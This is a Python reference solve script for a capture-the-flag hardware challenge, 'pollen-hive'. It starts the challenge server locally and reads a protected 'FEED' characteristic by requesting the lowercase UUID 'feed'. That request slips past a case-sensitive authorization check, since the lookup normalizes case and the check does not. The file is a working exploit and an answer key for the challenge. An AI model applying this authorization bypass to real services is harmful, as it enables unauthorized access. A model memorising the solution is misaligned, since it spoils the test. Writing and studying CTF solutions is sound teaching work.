#!/usr/bin/env python3
"""
Reference exploit for pollen-hive.

Starts the challenge server locally (FLAG injected via env var), then reads
the protected "FEED" characteristic using a lowercase UUID to bypass the
case-sensitive authorization check (the lookup table normalizes case, the
protection check doesn't).

Run inside the project venv:
    cd /home/nivriti/L3m0nCTF-finals
    . .venv/bin/activate
    python3 hardware/pollen-hive/solve/solve.py
"""
import json
import os
import pathlib
import socket
import subprocess
import sys
import time

HERE = pathlib.Path(__file__).parent
SERVER = HERE.parent / "src" / "server.py"
FLAG = (HERE / "FLAG.txt").read_text().strip()
PORT = 9999


def send(sock, obj):
    sock.sendall((json.dumps(obj) + "\n").encode())
    return json.loads(sock.makefile().readline())


def main():
    env = os.environ.copy()
    env["FLAG"] = FLAG
    proc = subprocess.Popen(
        [sys.executable, str(SERVER)],
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        for _ in range(50):
            try:
                sock = socket.create_connection(("127.0.0.1", PORT), timeout=0.2)
                break
            except OSError:
                time.sleep(0.1)
        rf = sock.makefile()
        banner = json.loads(rf.readline())
        print(f"[*] banner: {banner}")

        def req(obj):
            sock.sendall((json.dumps(obj) + "\n").encode())
            return json.loads(rf.readline())

        print("[*] reading FEED (uppercase) without bonding (expect denied)...")
        print("   ->", req({"op": "read", "uuid": "FEED"}))

        print("[*] reading feed (lowercase) without bonding...")
        resp = req({"op": "read", "uuid": "feed"})
        print("   ->", resp)

        assert resp.get("value") == FLAG, "exploit did not recover the flag"
        print(f"[+] SOLVED — flag: {resp['value']}")
    finally:
        proc.terminate()
        proc.wait(timeout=5)


if __name__ == "__main__":
    main()
